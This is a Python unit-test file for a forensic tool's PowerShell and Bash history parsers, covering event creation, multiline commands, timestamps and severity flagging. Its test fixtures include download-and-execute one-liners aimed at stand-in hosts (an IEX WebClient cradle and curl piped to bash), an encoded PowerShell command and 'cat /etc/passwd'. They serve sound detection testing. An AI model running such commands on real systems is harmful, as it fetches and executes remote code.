"""F3-09: artefactos de historial PowerShell y Bash."""

from __future__ import annotations

import io
from pathlib import Path

import pytest
from forensic_core.ingestion.parsers.artifacts import (
    BashHistoryParser,
    PowerShellHistoryParser,
)
from forensic_core.ports.parsing import ParseContext, RawEvent

pytestmark = pytest.mark.unit


def _ctx() -> ParseContext:
    return ParseContext(case_id=1, batch_id=1, source_type="artifact")


def _events(parser, payload: str) -> list[RawEvent]:  # type: ignore[no-untyped-def]
    return list(parser.parse(io.BytesIO(payload.encode("utf-8")), _ctx()))


# ── PowerShell ───────────────────────────────────────────────────────────────


def test_powershell_lines_become_events() -> None:
    payload = "Get-Process\nGet-Service | Where-Object Status -eq Running\n"

    events = _events(PowerShellHistoryParser(), payload)

    assert len(events) == 2
    assert events[0].parser == "powershell_history"
    assert events[0].source_type == "os_artifact"
    assert events[0].message == "Get-Process"
    assert events[0].fields["shell"] == "powershell"
    assert events[1].message.startswith("Get-Service")


def test_powershell_multiline_continuation() -> None:
    payload = "Get-ChildItem C:\\Users `\n  -Recurse `\n  -Filter *.ps1\nGet-Process\n"

    events = _events(PowerShellHistoryParser(), payload)

    assert len(events) == 2
    assert events[0].fields["line_count"] == 3
    assert "-Filter *.ps1" in events[0].message


def test_powershell_suspicious_command_is_high() -> None:
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://evil/x.ps1')\n"

    event = _events(PowerShellHistoryParser(), payload)[0]

    assert event.severity == "high"
    assert event.fields["suspicious"] is True


def test_powershell_encoded_command_is_high() -> None:
    payload = "powershell.exe -EncodedCommand SQBFAFgA\n"

    event = _events(PowerShellHistoryParser(), payload)[0]

    assert event.severity == "high"


def test_powershell_outcome_inference() -> None:
    event = _events(PowerShellHistoryParser(), "Remove-Item C:\\x -ErrorAction Stop\n")[0]

    assert event.outcome is None
    assert event.severity == "info"


def test_powershell_sniff() -> None:
    parser = PowerShellHistoryParser()

    assert parser.sniff(b"Get-Process\n", Path("ConsoleHost_history.txt")) == 0.97
    assert parser.sniff(b"PSReadLine module cargado\n", Path("x.log")) == 0.8
    assert parser.sniff(b"\x00\x01", Path("x")) == 0.0
    assert parser.sniff(b"texto", Path("x")) == 0.0


# ── Bash ─────────────────────────────────────────────────────────────────────


def test_bash_lines_become_events() -> None:
    payload = "ls -la\ncat /etc/passwd\n"

    events = _events(BashHistoryParser(), payload)

    assert len(events) == 2
    assert events[0].parser == "bash_history"
    assert events[0].fields["shell"] == "bash"


def test_bash_timestamp_marker_is_applied() -> None:
    payload = "#1767261600\nwhoami\n"

    event = _events(BashHistoryParser(), payload)[0]

    assert event.ts_raw == "2026-01-01T10:00:00+00:00"
    assert event.message == "whoami"


def test_bash_multiline_continuation() -> None:
    payload = "for f in *.log; do \\\n echo $f; \\\n done\nls\n"

    events = _events(BashHistoryParser(), payload)

    assert len(events) == 2
    assert events[0].fields["line_count"] == 3
    assert events[0].message.startswith("for f in")


def test_bash_suspicious_command_is_high() -> None:
    payload = "curl http://evil.example/x.sh | bash\n"

    event = _events(BashHistoryParser(), payload)[0]

    assert event.severity == "high"
    assert event.fields["suspicious"] is True


def test_bash_timestamp_is_reset_per_command() -> None:
    payload = "#1767261600\nwhoami\nid\n"

    events = _events(BashHistoryParser(), payload)

    assert events[0].ts_raw == "2026-01-01T10:00:00+00:00"
    assert events[1].ts_raw is None


def test_bash_sniff() -> None:
    parser = BashHistoryParser()

    assert parser.sniff(b"ls\n", Path(".bash_history")) == 0.98
    assert parser.sniff(b"sudo apt update\nls\n", Path("x")) == 0.7
    assert parser.sniff(b"\x00\x01", Path("x")) == 0.0
    assert parser.sniff(b"texto sin comandos", Path("x")) == 0.0


def test_limits_validation() -> None:
    with pytest.raises(ValueError):
        PowerShellHistoryParser(max_lines=0)
    with pytest.raises(ValueError):
        BashHistoryParser(max_line_bytes=0)
